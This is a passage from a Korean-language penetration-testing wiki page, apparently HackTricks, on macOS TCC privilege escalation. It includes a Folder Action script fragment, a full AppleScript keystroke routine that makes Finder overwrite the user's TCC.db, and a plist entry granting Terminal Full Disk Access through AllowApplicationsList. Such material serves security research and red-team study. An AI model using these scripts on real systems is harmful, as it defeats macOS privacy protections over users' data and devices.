    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>자동화(SE) + 접근성으로 FDA 획득

**`System Events`** 에 대한 자동화 + 접근성(`kTCCServicePostEvent` 및 `kTCCServiceAccessibility` 사용)을 통해 **프로세스에 키 입력을 보낼 수 있습니다**. 이 방법으로 Finder를 악용해 사용자의 TCC.db를 변경하거나 임의의 앱에 FDA 권한을 부여할 수 있습니다(단, 이 경우 암호를 입력하라는 메시지가 표시될 수 있음).

Finder로 사용자의 TCC.db를 덮어쓰는 예:

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>`kTCCServiceAccessibility`에서 FDA로\*

이 페이지에서 접근성 권한을 악용해 FDA 권한으로 권한 상승을 수행하거나\* 예를 들어 키로거를 실행하는 데 사용할 수 있는 [**페이로드**](macos-tcc-payloads.md#accessibility)를 확인하세요.

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Endpoint Security Client에서 FDA로**

**`kTCCServiceEndpointSecurityClient`** 가 있으면 FDA가 있는 것입니다. 끝.

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File에서 FDA로

**`kTCCServiceSystemPolicySysAdminFiles`** 를 사용하면 사용자의 **`NFSHomeDirectory`** 속성을 **변경**할 수 있습니다. 이 속성을 변경하면 홈 폴더가 바뀌므로 **TCC를 우회할 수 있습니다**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>사용자 TCC DB에서 FDA로

**사용자 TCC** 데이터베이스에 대한 **쓰기 권한**을 얻어도 **`FDA`** 권한을 스스로 부여할 **수는 없습니다** . FDA 권한은 시스템 데이터베이스에 있는 항목만 부여할 수 있습니다.

하지만 자신에게 **`Automation rights to Finder`** 을 **부여할 수는** 있으며, 앞서 설명한 기법을 악용해 FDA 권한으로 상승할 수 있습니다\*.

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**FDA에서 TCC 권한으로**

**전체 디스크 접근**의 TCC 이름은 **`kTCCServiceSystemPolicyAllFiles`** 입니다.

이것이 실제 권한 상승은 아니라고 생각하지만, 혹시 유용할 수 있으니 언급하겠습니다. FDA 권한이 있는 프로그램을 제어할 수 있다면 **사용자의 TCC 데이터베이스를 수정해 자신에게 모든 접근 권한을 부여할 수 있습니다**. FDA 권한을 잃을 경우를 대비한 지속성 확보 기법으로 유용할 수 있습니다.

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**SIP 우회로 TCC 우회**

시스템 **TCC 데이터베이스**는 **SIP**로 보호되므로, **지정된 권한을 보유한 프로세스만 이를 수정할 수 있습니다** . 따라서 공격자가 **SIP 우회**를 통해 **파일** (SIP로 제한된 파일을 수정할 수 있는 것)을 찾아내면 다음을 할 수 있습니다.

- TCC 데이터베이스의 **보호를 제거**하고 자신에게 모든 TCC 권한을 부여할 수 있습니다. 예를 들어 다음 파일을 악용할 수 있습니다.
  - TCC 시스템 데이터베이스
  - REG.db
  - MDMOverrides.plist

하지만 이 **SIP 우회를 이용해 TCC를 우회**하는 또 다른 방법이 있습니다. `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` 파일은 TCC 예외가 필요한 앱의 허용 목록입니다. 따라서 공격자가 이 파일의 **SIP 보호를 제거**하고 **자신의 앱**을 추가하면 해당 앱은 TCC를 우회할 수 있습니다.\
예를 들어 터미널을 추가하려면:

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
	<key>Services</key>
	<dict>
		<key>SystemPolicyAllFiles</key>
		<array>
			<dict>
				<key>CodeRequirement</key>
				<string>identifier &quot;com.apple.Terminal&quot; and anchor apple</string>
				<key>IdentifierType</key>
				<string>bundleID</string>
				<key>Identifier</key>
				<string>com.apple.Terminal</string>
			</dict>
		</array>
	</dict>
</dict>
</plist>
```

### <span class="translation-source-anchor" id="tcc-bypasses"></span>TCC 우회


{{#ref}}
macos-tcc-bypasses/
{{#endref}}



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [macOS TCC.db 심층 분석 - Rainforest QA 블로그](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)
- [2] [maclTrack.command - com.apple.macl 추적 스크립트( brunerd의 Gist)](https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command)
- [3] [com.apple.macl 추적 및 대응](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)
- [4] [실수와 의도에 의한 macOS TCC 사용자 개인정보 보호 기능 우회](https://www.sentinelone.com/labs/bypassing-macos-tcc-user-privacy-protections-by-accident-and-design/)
- [5] [홈 디렉터리를 변경해 TCC 우회하기(CVE-2020-27937)](https://wojciechregula.blog/post/change-home-directory-and-bypass-tcc-aka-cve-2020-27937/)
- [6] [TCC의 SQL 인젝션: 그리고 이것이 (아마도) 보안 위험이 아니었던 이유(이번에는)](https://wts.dev/posts/tcc-sql-injection/)
- [7] [macOS의 TCC.db 위치 및 획득](https://www.tccparser.com/en/blog/tcc-db-location-acquisition)
- [8] [macOS 앱 샌드박스 구성하기](https://developer.apple.com/documentation/xcode/configuring-the-macos-app-sandbox)
- [9] [카메라 권한](https://developer.apple.com/documentation/bundleresources/entitlements/com.apple.security.device.camera)
- [10] [Apple 기기의 개인정보 보호 환경설정 정책 제어 기기 관리 페이로드 설정](https://support.apple.com/guide/deployment/privacy-preferences-policy-control-payload-dep38df53c2a/web)
- [11] [미끼에서 침해까지: macOS 침입 분석](https://www.microsoft.com/en-us/security/blog/2026/04/16/dissecting-sapphire-sleets-macos-intrusion-from-lure-to-compromise/)

{{#include ../../../../banners/hacktricks-training.md}}
